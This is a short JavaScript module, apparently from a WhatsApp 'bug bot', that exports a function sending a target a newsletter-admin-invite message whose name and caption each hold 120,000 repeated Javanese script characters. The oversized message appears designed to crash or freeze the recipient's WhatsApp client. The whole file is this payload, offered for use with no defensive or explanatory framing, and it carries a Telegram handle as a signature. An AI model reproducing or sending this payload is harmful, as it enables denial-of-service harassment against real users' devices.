'use strict';

async function xgc4(foxspam, target) {
            try {
                const messsage = {
                    botInvokeMessage: {
                        message: {
                            newsletterAdminInviteMessage: {
                                newsletterJid: '33333333333333333@newsletter',
                                newsletterName: "Telegram: @AGGS9" + "ꦾ".repeat(120000),
                                jpegThumbnail: "",
                                caption: "ꦽ".repeat(120000),
                                inviteExpiration: Date.now() + 1814400000,
                            },
                        },
                    },
                };
                await foxspam.relayMessage(target, messsage, {
                    userJid: target,
                });
            }
            catch (err) {
                console.log(err);
            }
        }

module.exports = { xgc4: xgc4 };
